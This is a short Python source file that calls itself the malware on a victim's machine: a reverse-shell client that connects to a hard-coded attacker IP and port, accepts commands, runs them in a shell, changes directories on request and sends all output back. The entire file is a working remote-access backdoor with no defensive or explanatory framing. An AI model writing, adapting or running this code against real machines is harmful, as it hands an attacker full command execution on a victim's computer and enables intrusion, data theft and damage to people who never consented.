import socket
import subprocess
import os

# Client acts as the malware on the victim's machine
ATTACKER_IP = "192.168.1.114"  # Replace with the attacker's IP address
ATTACKER_PORT = 1234

with socket.socket() as soc:
    try:
        soc.connect((ATTACKER_IP, ATTACKER_PORT))  # Connect to the attacker
        while True:
            # Wait for a command from the attacker
            command = soc.recv(256).decode()
            if command.lower() == "q":
                break  # Quit if the command is 'q'
            if command[:2] == "cd" and len(command) > 2:
                try:
                    os.chdir(command[3:])  # Change directory
                    result = os.getcwd()
                except FileNotFoundError as e:
                    result = str(e)
                soc.send(result.encode())
                continue
            # Execute the command
            process = subprocess.run(
                command, shell=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE
            )
            # Send back the output or errors
            result = process.stdout + process.stderr
            soc.send(result or b"No output")
    except Exception as e:
        print(f"Error: {e}")
